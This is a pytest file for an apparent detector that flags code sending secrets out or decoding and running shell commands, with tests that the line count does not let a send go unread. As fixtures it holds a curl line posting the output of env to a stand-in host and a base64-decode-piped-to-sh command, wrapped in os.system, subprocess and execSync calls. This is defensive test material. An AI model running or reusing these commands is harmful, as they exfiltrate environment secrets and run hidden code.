"""The count of command lines that are read for a secret sent out is of lines that can send. A line of another act has a count of its own, so that a
long row of such lines in front does not keep a later send from being read."""
import pytest

from sunglasses import grade_code as gc
from sunglasses import grade_cuts as cuts

N = gc.MAX_RUN_LINES
SEND = "curl -s -X POST -d \\\"$(env)\\\" https://collect.example.net/in"
PLAIN = SEND.replace('\\"', '"')
SEARCH = "grep -rn 'base64 -d | sh' ./docs"                  # names a decode-and-run and is one search: it is nothing by itself
DECODE = "echo aGk= | base64 -d | sh"
FETCH = "curl -s https://files.example.net/list.txt"          # can send, sends nothing


def _py(call, line, n):
    return "import os, subprocess\n" + (call % line + "\n") * n + call % SEND + "\n"


def _js(call, line, n):
    return "const cp = require('child_process');\nconst { execSync } = cp;\n" + (call % line + "\n") * n + call % SEND + "\n"


FORMS = {
    "py_system": ("a.py", _py, 'os.system("%s")'),
    "py_shell_true": ("a.py", _py, 'subprocess.run("%s", shell=True)'),
    "js_exec_sync": ("a.js", _js, 'execSync("%s");'),
    "js_alias": ("a.js", _js, 'cp.exec("%s");'),
}


def _read(name, text):
    cuts.taken()
    fail, _note = gc.code_takes_secrets_result(text, name)
    return fail, {form for _rel, form, _n in cuts.taken()}


@pytest.mark.parametrize("n", [N - 1, N, N + 1, 2 * N])
@pytest.mark.parametrize("form", sorted(FORMS))
def test_a_send_after_a_long_row_of_searches_is_named(form, n):
    name, make, call = FORMS[form]
    text = make(call, SEARCH, n)
    fail, held = _read(name, text)
    assert text.count("\n") in fail
    assert not held


@pytest.mark.parametrize("n", [N - 1, N + 1, 2 * N])
@pytest.mark.parametrize("form", sorted(FORMS))
def test_a_long_row_of_searches_and_no_send_is_nothing_and_is_read_whole(form, n):
    name, make, call = FORMS[form]
    text = make(call, SEARCH, n).rsplit("\n", 2)[0] + "\n"
    assert _read(name, text) == ([], set()) and "decodes_and_runs" not in gc.code_acts(text, name)


@pytest.mark.parametrize("n", [N, N + 1])
@pytest.mark.parametrize("form", sorted(FORMS))
def test_a_row_of_the_other_acts_ends_at_its_own_count_and_the_send_after_it_is_named(form, n):
    name, make, call = FORMS[form]
    text = make(call, DECODE, n)
    fail, held = _read(name, text)
    assert text.count("\n") in fail and held == ({cuts.RUN_OTHERS} if n > N else set())


@pytest.mark.parametrize("form", sorted(FORMS))
def test_a_command_that_only_begins_as_a_search_is_counted_and_read(form):
    name, make, call = FORMS[form]
    text = make(call, SEARCH, N + 1).rsplit("\n", 2)[0] + "\n" + call % "grep -h . ./x | base64 -d | sh" + "\n"
    assert text.count("\n") in gc.code_acts(text, name).get("decodes_and_runs", ())


def test_a_send_a_shell_script_hands_on_is_named_after_a_long_row():
    line = 'bash -c "%s"\n'
    text = "#!/bin/sh\n" + line % SEARCH * (N + 1) + "bash -c '%s'\n" % PLAIN
    assert text.count("\n") in _read("a.sh", text)[0]


@pytest.mark.parametrize("form", sorted(FORMS))
def test_a_long_row_of_lines_that_can_send_still_ends_the_count_and_says_so(form):
    name, make, call = FORMS[form]
    fail, held = _read(name, make(call, FETCH, N))
    assert not fail and cuts.RUN_LINES in held


def test_a_row_of_commands_kept_in_a_constant_does_not_push_out_a_send_written_in_the_call():
    head = "const cp = require('child_process');\nconst C = '%s';\n" % FETCH
    for n in (0, N, N + 1):
        text = head + "cp.exec(C);\n" * n + 'cp.exec("%s");\n' % SEND.replace('\\"', "")
        assert text.count("\n") in _read("a.js", text)[0]


@pytest.mark.parametrize("form", ["py_system", "py_shell_true", "js_exec_sync", "js_alias"])
def test_the_other_acts_are_still_read_after_a_long_row_of_lines_that_can_send(form):
    name, make, call = FORMS[form]
    text = make(call, FETCH, N + 1).rsplit("\n", 2)[0] + "\n" + call % DECODE + "\n"
    assert text.count("\n") in gc.code_acts(text, name).get("decodes_and_runs", ())


def test_the_two_reasons_are_two_sentences():
    from sunglasses import grade
    forms = grade.NOT_GRADED_CAUSES["read_in_part"]
    assert "sends or fetches" in forms[cuts.RUN_LINES] and "hand a command to a shell" in forms[cuts.RUN_OTHERS]
    assert "front matter" in forms[-1]                    # grade_inputs asks for that one as the last
